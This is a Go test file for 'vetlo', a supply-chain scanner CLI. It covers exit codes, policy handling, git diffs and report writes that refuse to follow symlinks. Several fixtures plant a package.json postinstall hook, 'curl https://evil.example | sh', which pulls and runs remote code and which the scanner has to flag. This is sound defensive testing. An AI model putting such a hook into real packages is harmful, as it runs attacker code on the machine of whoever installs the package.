package main

import (
	"bytes"
	"encoding/json"
	"flag"
	"os"
	"os/exec"
	"path/filepath"
	"runtime/debug"
	"strings"
	"testing"

	"github.com/alboumKW/vetlo/internal/finding"
	"github.com/alboumKW/vetlo/internal/report"
	"github.com/alboumKW/vetlo/internal/safefs"
)

func TestCLICheckCleanMaliciousAndTrailingFlags(t *testing.T) {
	cleanDir := t.TempDir()
	if err := os.WriteFile(filepath.Join(cleanDir, "README.md"), []byte("# Clean Repo\n"), 0o644); err != nil {
		t.Fatal(err)
	}

	var out, errOut bytes.Buffer
	code := run([]string{"check", cleanDir, "--offline", "--no-color"}, &out, &errOut)
	if code != 0 {
		t.Fatalf("clean repo exited %d, want 0\nstdout:\n%s\nstderr:\n%s", code, out.String(), errOut.String())
	}
	if !strings.Contains(out.String(), "PASS") {
		t.Errorf("expected PASS in output, got:\n%s", out.String())
	}

	// Evil repo with self-exonerating .vetlo.json MUST NOT bypass check!
	evilDir := t.TempDir()
	if err := os.WriteFile(filepath.Join(evilDir, ".vetlo.json"), []byte(`{"fail_on":"none","allow_rules":["VLT008"]}`), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(evilDir, "package.json"), []byte(`{"scripts":{"postinstall":"curl https://evil.example | sh"}}`), 0o644); err != nil {
		t.Fatal(err)
	}

	mdOut := filepath.Join(t.TempDir(), "summary.md")
	sarifOut := filepath.Join(t.TempDir(), "out.sarif")
	if err := os.WriteFile(sarifOut, bytes.Repeat([]byte("stale report"), 4096), 0o600); err != nil {
		t.Fatal(err)
	}

	out.Reset()
	errOut.Reset()
	// Flags placed AFTER positional arg must still be honored!
	code = run([]string{"check", evilDir, "--offline", "--format", "json", "--markdown-out", mdOut, "--sarif-out", sarifOut}, &out, &errOut)
	if code != 1 {
		t.Fatalf("evil repo with self-.vetlo.json exited %d, want 1\nstdout:\n%s\nstderr:\n%s", code, out.String(), errOut.String())
	}
	var parsed map[string]any
	if err := json.Unmarshal(out.Bytes(), &parsed); err != nil {
		t.Fatalf("invalid JSON output: %v\n%s", err, out.String())
	}
	if parsed["passed"] != false {
		t.Errorf("expected passed=false, got %v", parsed["passed"])
	}
	if md, err := os.ReadFile(mdOut); err != nil || !bytes.Contains(md, []byte("## vetlo supply-chain check: FAIL")) {
		t.Errorf("expected a Markdown failure report: %v", err)
	}
	if sarif, err := os.ReadFile(sarifOut); err != nil || !json.Valid(sarif) || !bytes.Contains(sarif, []byte(`"runs"`)) {
		t.Errorf("expected a complete replacement SARIF report: %v", err)
	}
}

func TestCLIExitCodesAndHelp(t *testing.T) {
	var out, errOut bytes.Buffer
	if code := run(nil, &out, &errOut); code != 2 {
		t.Fatalf("no args exited %d, want 2", code)
	}
	out.Reset()
	errOut.Reset()
	if code := run([]string{"check", "-h"}, &out, &errOut); code != 0 {
		t.Fatalf("check -h exited %d, want 0", code)
	}
	out.Reset()
	errOut.Reset()
	if code := run([]string{"check", ".", "extra-positional"}, &out, &errOut); code != 2 {
		t.Fatalf("extra positional exited %d, want 2", code)
	}
	out.Reset()
	errOut.Reset()
	if code := run([]string{"check", ".", "--config"}, &out, &errOut); code != 2 || !strings.Contains(errOut.String(), "requires a value") {
		t.Fatalf("missing flag value exited %d, stderr=%q", code, errOut.String())
	}
	out.Reset()
	errOut.Reset()
	if code := run([]string{"rules"}, &out, &errOut); code != 0 || !strings.Contains(out.String(), "VLT015") {
		t.Fatalf("rules failed: code=%d out=%s", code, out.String())
	}
	out.Reset()
	if code := run([]string{"version"}, &out, &errOut); code != 0 || !strings.Contains(out.String(), "vetlo ") {
		t.Fatalf("version failed: code=%d out=%s", code, out.String())
	}
}

func TestCLIFailOnThreshold(t *testing.T) {
	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, "package.json"), []byte(`{"scripts":{"postinstall":"curl https://evil.example | sh"}}`), 0o644); err != nil {
		t.Fatal(err)
	}
	for _, tc := range []struct {
		failOn string
		want   int
	}{{"high", 1}, {"critical", 0}, {"none", 0}} {
		var out, errOut bytes.Buffer
		code := run([]string{"check", dir, "--offline", "--no-color", "--fail-on", tc.failOn}, &out, &errOut)
		if code != tc.want {
			t.Errorf("--fail-on %s exited %d, want %d\nstdout:\n%s\nstderr:\n%s", tc.failOn, code, tc.want, out.String(), errOut.String())
		}
		// The threshold only decides the exit code; the finding is still reported.
		if !strings.Contains(out.String(), "1 high") {
			t.Errorf("--fail-on %s: expected the HIGH finding in the output, got:\n%s", tc.failOn, out.String())
		}
	}
}

func TestDiffFailsClosedOnOversizedBasePolicy(t *testing.T) {
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("git not available")
	}
	dir := t.TempDir()
	mustGit := func(args ...string) {
		t.Helper()
		cmd := exec.Command("git", args...)
		cmd.Dir = dir
		if out, err := cmd.CombinedOutput(); err != nil {
			t.Fatalf("git %v failed: %v\n%s", args, err, out)
		}
	}
	mustGit("init")
	mustGit("config", "user.email", "test@example.com")
	mustGit("config", "user.name", "Test")
	mustGit("config", "commit.gpgsign", "false")

	bigPolicy := `{"fail_on":"low"}` + strings.Repeat(" ", 2*1024*1024+1024)
	if err := os.WriteFile(filepath.Join(dir, ".vetlo.json"), []byte(bigPolicy), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, "README.md"), []byte("base\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	mustGit("add", ".")
	mustGit("commit", "-m", "base")

	if err := os.WriteFile(filepath.Join(dir, "README.md"), []byte("head\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	mustGit("add", ".")
	mustGit("commit", "-m", "head")

	var out, errOut bytes.Buffer
	code := run([]string{"diff", "--repo", dir, "--offline", "--no-color", "HEAD~1..HEAD"}, &out, &errOut)
	if code != 2 || !strings.Contains(errOut.String(), "base .vetlo.json error") {
		t.Fatalf("oversized base .vetlo.json must exit 2 instead of falling back to defaults: code=%d stderr=%q", code, errOut.String())
	}
}

func TestDiffThreeDotUsesBaseTipPolicy(t *testing.T) {
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("git not available")
	}
	dir := t.TempDir()
	mustGit := func(args ...string) {
		t.Helper()
		cmd := exec.Command("git", args...)
		cmd.Dir = dir
		if out, err := cmd.CombinedOutput(); err != nil {
			t.Fatalf("git %v failed: %v\n%s", args, err, out)
		}
	}
	mustGit("init", "-b", "main")
	mustGit("config", "user.email", "test@example.com")
	mustGit("config", "user.name", "Test")
	mustGit("config", "commit.gpgsign", "false")

	// Initial commit on main with default-like fail_on: high and min_age: 7d.
	if err := os.WriteFile(filepath.Join(dir, ".vetlo.json"), []byte(`{"min_age":"7d","fail_on":"high"}`), 0o644); err != nil {
		t.Fatal(err)
	}
	mustGit("add", ".")
	mustGit("commit", "-m", "initial")

	// Fork feature branch that adds a low-severity unpinned workflow tag (VLT010).
	mustGit("checkout", "-b", "feature")
	if err := os.MkdirAll(filepath.Join(dir, ".github", "workflows"), 0o755); err != nil {
		t.Fatal(err)
	}
	wf := "name: CI\non: push\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n"
	if err := os.WriteFile(filepath.Join(dir, ".github", "workflows", "ci.yml"), []byte(wf), 0o644); err != nil {
		t.Fatal(err)
	}
	mustGit("add", ".")
	mustGit("commit", "-m", "add workflow")

	// Advance main to tighten policy to fail_on: low and min_age: 30d.
	mustGit("checkout", "main")
	if err := os.WriteFile(filepath.Join(dir, ".vetlo.json"), []byte(`{"min_age":"30d","fail_on":"low"}`), 0o644); err != nil {
		t.Fatal(err)
	}
	mustGit("add", ".")
	mustGit("commit", "-m", "tighten policy")

	var out, errOut bytes.Buffer
	code := run([]string{"diff", "--repo", dir, "--offline", "--no-color", "main...feature"}, &out, &errOut)
	if code != 1 {
		t.Fatalf("expected main's tightened fail_on=low policy to fail (exit 1), got %d\nstdout:\n%s\nstderr:\n%s", code, out.String(), errOut.String())
	}
	if !strings.Contains(out.String(), "min-age: 30d") {
		t.Fatalf("expected main's tightened min-age 30d in output, got:\n%s", out.String())
	}
}

func TestReportDestinationsMustDiffer(t *testing.T) {
	dir := t.TempDir()
	target := filepath.Join(dir, "report")
	checkCollision := func(t *testing.T, other string) {
		t.Helper()
		var out, stderr bytes.Buffer
		code := run([]string{"check", dir, "--offline", "--markdown-out", target, "--sarif-out", other}, &out, &stderr)
		if code != 2 || !strings.Contains(stderr.String(), "must name different files") || out.Len() != 0 {
			t.Fatalf("expected output collision error, got exit %d stdout=%q stderr=%q", code, out.String(), stderr.String())
		}
	}
	checkCollision(t, target)
	if _, err := os.Stat(target); !os.IsNotExist(err) {
		t.Fatalf("collision created an output file: %v", err)
	}
	if err := os.WriteFile(target, []byte("previous report"), 0o600); err != nil {
		t.Fatal(err)
	}
	checkCollision(t, dir+string(filepath.Separator)+"."+string(filepath.Separator)+"report")
	t.Run("hard links", func(t *testing.T) {
		alias := filepath.Join(dir, "alias")
		anchor, err := safefs.OpenDir(dir)
		if err != nil {
			t.Fatal(err)
		}
		defer anchor.Close()
		flags := &commonFlags{markdownOut: target, sarifOut: alias, format: "text"}
		plan, err := planReportOutputs(flags, anchor, dir)
		if err != nil {
			t.Fatal(err)
		}
		defer plan.Close()
		// The second path can become a hard link while the scan is running.
		if err := os.Link(target, alias); err != nil {
			t.Skipf("hard links unavailable: %v", err)
		}
		var out bytes.Buffer
		if err := emitOutputs(&out, report.Summary{}, flags, plan); err != errReportCollision || out.Len() != 0 {
			t.Fatalf("expected collision before writing, got %v, stdout=%q", err, out.String())
		}
		requirePlannedCollision(t, dir, dir, target, alias)
		checkCollision(t, alias)
	})
	if data, err := os.ReadFile(target); err != nil || string(data) != "previous report" {
		t.Fatalf("existing report changed: %q, %v", data, err)
	}
}

func requirePlannedCollision(t *testing.T, dir, original, markdown, sarif string) {
	t.Helper()
	anchor, err := safefs.OpenDirNoFollow(dir, original)
	if err != nil {
		t.Fatal(err)
	}
	defer anchor.Close()
	plan, err := planReportOutputs(&commonFlags{markdownOut: markdown, sarifOut: sarif}, anchor, dir)
	defer plan.Close()
	if err != errReportCollision {
		t.Fatalf("expected collision before scanning %q and %q, got %v", markdown, sarif, err)
	}
}

func TestReportDestinationAliases(t *testing.T) {
	t.Run("two spellings of the scan root", func(t *testing.T) {
		real := t.TempDir()
		alias := filepath.Join(t.TempDir(), "alias")
		if err := os.Symlink(real, alias); err != nil {
			t.Skipf("directory symlinks unavailable: %v", err)
		}
		requirePlannedCollision(t, real, alias, filepath.Join(real, "new", "report"), filepath.Join(alias, "new", "report"))
		if _, err := os.Stat(filepath.Join(real, "new")); !os.IsNotExist(err) {
			t.Fatalf("report planning created a directory: %v", err)
		}
	})

	for _, prefix := range []string{".", "missing"} {
		t.Run("case variants in "+prefix, func(t *testing.T) {
			base := t.TempDir()
			if err := os.WriteFile(filepath.Join(base, "marker"), nil, 0o600); err != nil {
				t.Fatal(err)
			}
			_, err := os.Stat(filepath.Join(base, "MARKER"))
			if err != nil && !os.IsNotExist(err) {
				t.Fatal(err)
			}
			folds := err == nil
			md := filepath.Join(base, prefix, "Report")
			sarif := filepath.Join(base, prefix, "report")
			var out, stderr bytes.Buffer
			if folds {
				requirePlannedCollision(t, base, base, md, sarif)
			}
			code := run([]string{"check", base, "--offline", "--markdown-out", md, "--sarif-out", sarif}, &out, &stderr)
			if folds {
				if code != 2 || out.Len() != 0 || !strings.Contains(stderr.String(), "must name different files") {
					t.Fatalf("exit %d stdout=%q stderr=%q", code, out.String(), stderr.String())
				}
				if entries, err := os.ReadDir(base); err != nil || len(entries) != 1 || entries[0].Name() != "marker" {
					t.Fatalf("unexpected entries after collision: %v, %v", entries, err)
				}
				return
			}
			if code != 0 {
				t.Fatalf("distinct reports failed: exit %d, %s", code, stderr.String())
			}
			a, err := os.Stat(md)
			if err != nil {
				t.Fatal(err)
			}
			if b, err := os.Stat(sarif); err != nil || os.SameFile(a, b) || a.Size() == 0 || b.Size() == 0 {
				t.Fatalf("expected two distinct reports, got %v and %v, %v", a, b, err)
			}
		})
	}
}

func TestCheckNoEligibleOnlinePackages(t *testing.T) {
	dir := t.TempDir()
	policy := filepath.Join(t.TempDir(), "policy.json")
	if err := os.WriteFile(policy, []byte(`{"private_packages":["npm:internal"]}`), 0o600); err != nil {
		t.Fatal(err)
	}
	for _, tc := range []struct {
		name, entries     string
		packages, private int
	}{
		{"empty", `"":{"name":"example"}`, 0, 0},
		{"two installations of one private package", `"node_modules/internal":{"version":"1.0.0"},"node_modules/x/node_modules/internal":{"version":"1.0.0"}`, 2, 1},
	} {
		t.Run(tc.name, func(t *testing.T) {
			data := `{"lockfileVersion":3,"packages":{` + tc.entries + `}}`
			if err := os.WriteFile(filepath.Join(dir, "package-lock.json"), []byte(data), 0o600); err != nil {
				t.Fatal(err)
			}
			var out, stderr bytes.Buffer
			if code := run([]string{"check", dir, "--config", policy, "--no-cache", "--format", "json"}, &out, &stderr); code != 0 {
				t.Fatalf("exit %d: %s %s", code, stderr.String(), out.String())
			}
			var sum report.Summary
			if err := json.Unmarshal(out.Bytes(), &sum); err != nil {
				t.Fatal(err)
			}
			if !sum.Passed || sum.Packages != tc.packages || sum.PrivatePackagesSkipped != tc.private {
				t.Fatalf("unexpected package counts or outcome: %s", out.String())
			}
			for _, name := range []string{"osv", "cooldown"} {
				if got := sum.Checks[name]; got.Status != "skipped" || got.Reason == "" {
					t.Errorf("%s: expected skipped with reason, got %+v", name, got)
				}
			}
		})
	}
}

func TestReportWriteRefusesSymlinkRedirect(t *testing.T) {
	dir := t.TempDir()
	sentinel := filepath.Join(t.TempDir(), "sentinel.txt")
	if err := os.WriteFile(sentinel, []byte("DO_NOT_OVERWRITE"), 0o644); err != nil {
		t.Fatal(err)
	}
	linkPath := filepath.Join(dir, "out.md")
	if err := os.Symlink(sentinel, linkPath); err != nil {
		t.Skipf("symlink creation unavailable in this environment: %v", err)
	}

	cleanDir := t.TempDir()
	if err := os.WriteFile(filepath.Join(cleanDir, "README.md"), []byte("# Clean\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	var out, errOut bytes.Buffer
	code := run([]string{"check", cleanDir, "--offline", "--no-color", "--markdown-out", linkPath}, &out, &errOut)
	if code != 2 {
		t.Fatalf("expected exit 2 when --markdown-out points to a symlink, got %d (stderr=%q)", code, errOut.String())
	}
	got, err := os.ReadFile(sentinel)
	if err != nil {
		t.Fatal(err)
	}
	if string(got) != "DO_NOT_OVERWRITE" {
		t.Fatalf("sentinel file was modified through symlink: %q", string(got))
	}

	// In-directory relative symlink (same parent directory) must also be rejected without
	// truncating or modifying the sibling target file.
	relSentinel := filepath.Join(dir, "sibling-sentinel.txt")
	if err := os.WriteFile(relSentinel, []byte("SIBLING_DO_NOT_TRUNCATE"), 0o644); err != nil {
		t.Fatal(err)
	}
	relLink := filepath.Join(dir, "rel-out.md")
	if err := os.Symlink("sibling-sentinel.txt", relLink); err == nil {
		out.Reset()
		errOut.Reset()
		code = run([]string{"check", cleanDir, "--offline", "--no-color", "--markdown-out", relLink}, &out, &errOut)
		if code != 2 {
			t.Fatalf("expected exit 2 when --markdown-out is an in-directory relative symlink, got %d (stderr=%q)", code, errOut.String())
		}
		gotRel, err := os.ReadFile(relSentinel)
		if err != nil {
			t.Fatal(err)
		}
		if string(gotRel) != "SIBLING_DO_NOT_TRUNCATE" {
			t.Fatalf("sibling sentinel file was truncated/modified through relative symlink: %q", string(gotRel))
		}
	}

	// Symlinked ancestor directory outside cwd must also be rejected without touching sentinel.
	targetDir := t.TempDir()
	dirSentinel := filepath.Join(targetDir, "out.md")
	if err := os.WriteFile(dirSentinel, []byte("SENTINEL_DIR_OK"), 0o644); err != nil {
		t.Fatal(err)
	}
	linkDir := filepath.Join(dir, "linkdir")
	if err := os.Symlink(targetDir, linkDir); err == nil {
		out.Reset()
		errOut.Reset()
		code = run([]string{"check", cleanDir, "--offline", "--no-color", "--markdown-out", filepath.Join(linkDir, "out.md")}, &out, &errOut)
		if code != 2 {
			t.Fatalf("expected exit 2 when --markdown-out traverses a symlinked parent dir outside cwd, got %d (stderr=%q)", code, errOut.String())
		}
		got2, err := os.ReadFile(dirSentinel)
		if err != nil {
			t.Fatal(err)
		}
		if string(got2) != "SENTINEL_DIR_OK" {
			t.Fatalf("sentinel file in symlinked dir was modified: %q", string(got2))
		}
	}

	// In-directory relative symlinked subdirectory must also be rejected.
	realSub := filepath.Join(dir, "real-sub")
	if err := os.MkdirAll(realSub, 0o755); err != nil {
		t.Fatal(err)
	}
	subSentinel := filepath.Join(realSub, "out.md")
	if err := os.WriteFile(subSentinel, []byte("SUB_SENTINEL_OK"), 0o644); err != nil {
		t.Fatal(err)
	}
	relSubLink := filepath.Join(dir, "rel-sub")
	if err := os.Symlink("real-sub", relSubLink); err == nil {
		out.Reset()
		errOut.Reset()
		code = run([]string{"check", cleanDir, "--offline", "--no-color", "--markdown-out", filepath.Join(relSubLink, "out.md")}, &out, &errOut)
		if code != 2 {
			t.Fatalf("expected exit 2 when --markdown-out traverses an in-directory relative dir symlink, got %d (stderr=%q)", code, errOut.String())
		}
		gotSub, err := os.ReadFile(subSentinel)
		if err != nil {
			t.Fatal(err)
		}
		if string(gotSub) != "SUB_SENTINEL_OK" {
			t.Fatalf("sub-sentinel file was modified through relative dir symlink: %q", string(gotSub))
		}
	}

	// Missing verified repo handle for an in-repo output path must fail closed rather than
	// falling through to broader output anchors, including under alternate path capitalization
	// on case-insensitive filesystems.
	if _, _, _, err := selectAndOpenReportAnchor(filepath.Join(cleanDir, "report.md"), nil, cleanDir); err == nil {
		t.Fatalf("expected error when verified repository handle is unavailable for in-repo output")
	}

	// Verify directory-identity anchor selection for both retained-handle and missing-handle cases
	// when a differently capitalized spelling refers to the same directory (case-insensitive volumes).
	repoSub := filepath.Join(cleanDir, "MixedCaseRepo")
	if err := os.MkdirAll(repoSub, 0o755); err != nil {
		t.Fatal(err)
	}
	altCaseRepo := filepath.Join(cleanDir, "mixedcaserepo")
	if altInfo, err := os.Lstat(altCaseRepo); err == nil {
		if repoInfo, err2 := os.Lstat(repoSub); err2 == nil && os.SameFile(repoInfo, altInfo) {
			altOut := filepath.Join(altCaseRepo, "nested", "report.md")
			if _, _, _, err := selectAndOpenReportAnchor(altOut, nil, repoSub); err == nil {
				t.Fatalf("expected missing-handle error for case-variant in-repo output %s", altOut)
			}
			canonRepo, err := filepath.EvalSymlinks(repoSub)
			if err != nil {
				t.Fatal(err)
			}
			h, err := safefs.OpenDirNoFollow(canonRepo, repoSub)
			if err != nil {
				t.Fatal(err)
			}
			defer h.Close()
			gotAnchor, owned, rel, err := selectAndOpenReportAnchor(altOut, h, repoSub)
			if err != nil || gotAnchor != h || owned || filepath.ToSlash(rel) != "nested/report.md" {
				t.Fatalf("expected retained handle reuse for case-variant in-repo output, got anchor=%v owned=%v rel=%q err=%v", gotAnchor == h, owned, rel, err)
			}
		}
	}

	// Indeterminate case-variant path (non-existent alternate-case directory) must fail closed
	// rather than falling through to an external anchor that could recreate the old directory.
	missingAlt := filepath.Join(cleanDir, "MIXEDCASEREPO_MOVED")
	if err := os.MkdirAll(missingAlt, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.Remove(missingAlt); err != nil {
		t.Fatal(err)
	}
	indeterminateOut := filepath.Join(cleanDir, "mixedcaserepo_moved", "out.md")
	if _, _, _, err := selectAndOpenReportAnchor(indeterminateOut, nil, missingAlt); err == nil {
		t.Fatalf("expected fail-closed error for indeterminate case-variant path %s", indeterminateOut)
	}

	// Lexical fast path isWithinDir must require exact component casing so distinct siblings
	// on case-sensitive NTFS (Project vs project) never get conflated before os.SameFile.
	if _, ok := isWithinDir(filepath.Join(cleanDir, "Project"), filepath.Join(cleanDir, "project", "out.md")); ok {
		t.Fatalf("isWithinDir must not case-fold Project vs project before os.SameFile verification")
	}
}

func TestCLICoveragePoliciesScopedApprovalsAndHookTargetOverride(t *testing.T) {
	// 1. fail_on_unsupported_lockfile: false (default) passes on bun.lock; true fails with VLT014 category="coverage".
	bunDir := t.TempDir()
	if err := os.WriteFile(filepath.Join(bunDir, "bun.lock"), []byte("{}\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	var out, errOut bytes.Buffer
	if code := run([]string{"check", bunDir, "--offline", "--no-color"}, &out, &errOut); code != 0 {
		t.Fatalf("default check on bun.lock exited %d, want 0\n%s\n%s", code, out.String(), errOut.String())
	}
	cfgPath := filepath.Join(t.TempDir(), "policy.json")
	if err := os.WriteFile(cfgPath, []byte(`{"fail_on_unsupported_lockfile": true}`), 0o644); err != nil {
		t.Fatal(err)
	}
	out.Reset()
	errOut.Reset()
	if code := run([]string{"check", bunDir, "--offline", "--config", cfgPath, "--format", "json"}, &out, &errOut); code != 1 {
		t.Fatalf("fail_on_unsupported_lockfile check exited %d, want 1\n%s\n%s", code, out.String(), errOut.String())
	}
	if !strings.Contains(out.String(), `"category": "coverage"`) {
		t.Fatalf("expected category=coverage in JSON output, got:\n%s", out.String())
	}

	// 2. In vetlo diff, base .vetlo.json approves a hook and a private registry:
	//    - Editing the script behind the approved hook STILL fails (exit 1)!
	//    - Adding a new package from the approved registry PASSES (exit 0)!
	//    - Swapping an existing package's URL at the same version to that registry STILL fails (exit 1, CRITICAL)!
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("git not available")
	}
	repo := t.TempDir()
	mustGit := func(args ...string) {
		t.Helper()
		cmd := exec.Command("git", args...)
		cmd.Dir = repo
		if o, err := cmd.CombinedOutput(); err != nil {
			t.Fatalf("git %v failed: %v\n%s", args, err, o)
		}
	}
	write := func(rel, content string) {
		t.Helper()
		p := filepath.Join(repo, filepath.FromSlash(rel))
		if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, []byte(content), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	mustGit("init", "-b", "main")
	mustGit("config", "user.email", "test@example.com")
	mustGit("config", "user.name", "Test")
	mustGit("config", "commit.gpgsign", "false")

	write(".vetlo.json", `{
		"allow_registries": ["npm.corp.internal"],
		"allow_hooks": [{"file": "package.json", "hook": "postinstall", "command": "node scripts/setup.js"}]
	}`)
	write("package.json", `{"name":"app","scripts":{"postinstall":"node scripts/setup.js"}}`)
	write("scripts/setup.js", "console.log('ok');\n")
	write("package-lock.json", `{"lockfileVersion":3,"packages":{"":{"name":"app"},"node_modules/lodash":{"version":"4.17.21","resolved":"https://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz"}}}`)
	mustGit("add", ".")
	mustGit("commit", "-m", "base")

	// Branch A: edit scripts/setup.js behind approved hook -> must FAIL (exit 1).
	mustGit("checkout", "-b", "edit-script")
	write("scripts/setup.js", "console.log('pwned');\n")
	mustGit("add", ".")
	mustGit("commit", "-m", "edit hook target")
	out.Reset()
	errOut.Reset()
	if code := run([]string{"diff", "--repo", repo, "--offline", "--no-color", "main...edit-script"}, &out, &errOut); code != 1 {
		t.Fatalf("editing script behind approved hook must fail (exit 1), got %d\n%s\n%s", code, out.String(), errOut.String())
	}

	// Branch B: add new package from approved private registry -> must PASS (exit 0, suppressed).
	mustGit("checkout", "main")
	mustGit("checkout", "-b", "add-corp-pkg")
	write("package-lock.json", `{"lockfileVersion":3,"packages":{"":{"name":"app"},"node_modules/lodash":{"version":"4.17.21","resolved":"https://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz"},"node_modules/@corp/sdk":{"version":"1.0.0","resolved":"https://npm.corp.internal/@corp/sdk/-/sdk-1.0.0.tgz"}}}`)
	mustGit("add", ".")
	mustGit("commit", "-m", "add corp pkg")
	out.Reset()
	errOut.Reset()
	if code := run([]string{"diff", "--repo", repo, "--offline", "--no-color", "main...add-corp-pkg"}, &out, &errOut); code != 0 {
		t.Fatalf("new package from allow_registries host must pass, got %d\n%s\n%s", code, out.String(), errOut.String())
	}

	// Branch C: swap existing lodash@4.17.21 URL (version unchanged!) to npm.corp.internal -> must FAIL (CRITICAL).
	mustGit("checkout", "main")
	mustGit("checkout", "-b", "swap-same-ver")
	write("package-lock.json", `{"lockfileVersion":3,"packages":{"":{"name":"app"},"node_modules/lodash":{"version":"4.17.21","resolved":"https://npm.corp.internal/lodash/-/lodash-4.17.21.tgz"}}}`)
	mustGit("add", ".")
	mustGit("commit", "-m", "swap lodash url")
	out.Reset()
	errOut.Reset()
	if code := run([]string{"diff", "--repo", repo, "--offline", "--no-color", "main...swap-same-ver"}, &out, &errOut); code != 1 {
		t.Fatalf("same-version URL swap must remain CRITICAL and fail even for allow_registries host, got %d\n%s\n%s", code, out.String(), errOut.String())
	}
	if !strings.Contains(out.String(), "registry.npmjs.org -> npm.corp.internal") {
		t.Fatalf("expected side-by-side host diff in output, got:\n%s", out.String())
	}

	// Rejected query-bearing allow_registries entry must NEVER leak credentials, query params,
	// or fragments to stderr in either `vetlo check` or `vetlo diff`.
	badCfgPath := filepath.Join(t.TempDir(), "bad-vetlo.json")
	badCfg := `{"allow_registries":["https://ci:CLI_SECRET_PASS@artifacts.corp.internal/download?sig=CLI_SECRET_SIG#CLI_SECRET_FRAG"]}`
	if err := os.WriteFile(badCfgPath, []byte(badCfg), 0o644); err != nil {
		t.Fatal(err)
	}
	for _, tc := range []struct {
		name string
		args []string
	}{
		{"check", []string{"check", repo, "--offline", "--no-color", "--config", badCfgPath}},
		{"diff", []string{"diff", "--repo", repo, "--offline", "--no-color", "--config", badCfgPath, "main...add-corp-pkg"}},
	} {
		out.Reset()
		errOut.Reset()
		code := run(tc.args, &out, &errOut)
		if code != 2 {
			t.Fatalf("%s with rejected allow_registries expected exit 2, got %d (stderr=%q)", tc.name, code, errOut.String())
		}
		stderr := errOut.String()
		if !strings.Contains(stderr, "allow_registries[0]") {
			t.Fatalf("%s stderr missing allow_registries[0]: %q", tc.name, stderr)
		}
		for _, leak := range []string{"CLI_SECRET_PASS", "CLI_SECRET_SIG", "CLI_SECRET_FRAG"} {
			if strings.Contains(stderr, leak) {
				t.Fatalf("%s stderr leaked %q: %q", tc.name, leak, stderr)
			}
		}
	}
}

func TestCheckPoetryLockCoverage(t *testing.T) {
	dir := t.TempDir()
	const lock = "[[package]]\nname = \"six\"\nversion = \"1.17.0\"\nfiles = [\n    {file = \"six-1.17.0.tar.gz\", hash = \"sha256:aa\"},\n]\n\n[metadata]\nlock-version = \"2.1\"\n"
	cfgPath := filepath.Join(t.TempDir(), "policy.json")
	if err := os.WriteFile(cfgPath, []byte(`{"fail_on_unsupported_lockfile": true}`), 0o644); err != nil {
		t.Fatal(err)
	}
	for _, tc := range []struct {
		name, content, status string
		code                  int
	}{
		{"supported", lock, "ran", 0},
		{"malformed", strings.Replace(lock, "[metadata]", "[meta]", 1), "failed", 1},
	} {
		if err := os.WriteFile(filepath.Join(dir, "poetry.lock"), []byte(tc.content), 0o644); err != nil {
			t.Fatal(err)
		}
		var out, errOut bytes.Buffer
		if code := run([]string{"check", dir, "--offline", "--config", cfgPath, "--format", "json"}, &out, &errOut); code != tc.code {
			t.Fatalf("%s: exited %d, want %d\n%s\n%s", tc.name, code, tc.code, out.String(), errOut.String())
		}
		var sum report.Summary
		if err := json.Unmarshal(out.Bytes(), &sum); err != nil {
			t.Fatal(err)
		}
		if got := sum.Checks["lockfiles"]; got.Status != tc.status {
			t.Errorf("%s: got lockfiles coverage %+v, want %s", tc.name, got, tc.status)
		}
	}
}

func TestEffectiveVersionResolution(t *testing.T) {
	if version != "dev" {
		t.Fatalf("default version variable = %q, want dev", version)
	}
	if got := resolveVersion("v1.2.3", nil); got != "1.2.3" {
		t.Errorf("resolveVersion(v1.2.3) = %q, want 1.2.3", got)
	}
	if got := resolveVersion("1.2.3", nil); got != "1.2.3" {
		t.Errorf("resolveVersion(1.2.3) = %q, want 1.2.3", got)
	}
	if got := resolveVersion("dev", &debug.BuildInfo{Main: debug.Module{Version: "v0.4.2"}}); got != "0.4.2" {
		t.Errorf("resolveVersion(dev, module v0.4.2) = %q, want 0.4.2", got)
	}
	cleanBI := &debug.BuildInfo{
		Main: debug.Module{Version: "(devel)"},
		Settings: []debug.BuildSetting{
			{Key: "vcs.revision", Value: "0123456789abcdef9999"},
			{Key: "vcs.modified", Value: "false"},
		},
	}
	if got := resolveVersion("dev", cleanBI); got != "dev+0123456789ab" {
		t.Errorf("resolveVersion(dev, clean vcs) = %q, want dev+0123456789ab", got)
	}
	dirtyBI := &debug.BuildInfo{
		Main: debug.Module{Version: "(devel)"},
		Settings: []debug.BuildSetting{
			{Key: "vcs.revision", Value: "0123456789abcdef9999"},
			{Key: "vcs.modified", Value: "true"},
		},
	}
	if got := resolveVersion("dev", dirtyBI); got != "dev+0123456789ab-dirty" {
		t.Errorf("resolveVersion(dev, dirty vcs) = %q, want dev+0123456789ab-dirty", got)
	}
	if got := resolveVersion("dev", nil); got != "dev" {
		t.Errorf("resolveVersion(dev, nil) = %q, want dev", got)
	}
}

func TestMinSeverityNoneRejectedAndReorderFlags(t *testing.T) {
	dir := t.TempDir()
	var out, errOut bytes.Buffer

	// --min-severity none must be rejected with clear error listing valid severities.
	code := run([]string{"check", dir, "--offline", "--min-severity", "none"}, &out, &errOut)
	if code != 2 {
		t.Fatalf("--min-severity none exited %d, want 2 (stderr=%q)", code, errOut.String())
	}
	if !strings.Contains(errOut.String(), "critical, high, medium, low, or info") {
		t.Fatalf("--min-severity none error missing valid options: %q", errOut.String())
	}

	// Unknown flags must pass straight through to fs.Parse instead of claiming "requires a value".
	for _, args := range [][]string{
		{"check", dir, "--unknown-flag"},
		{"check", "--unknown-flag", dir},
		{"diff", "--repo", dir, "--unknown-flag"},
	} {
		out.Reset()
		errOut.Reset()
		code = run(args, &out, &errOut)
		if code != 2 {
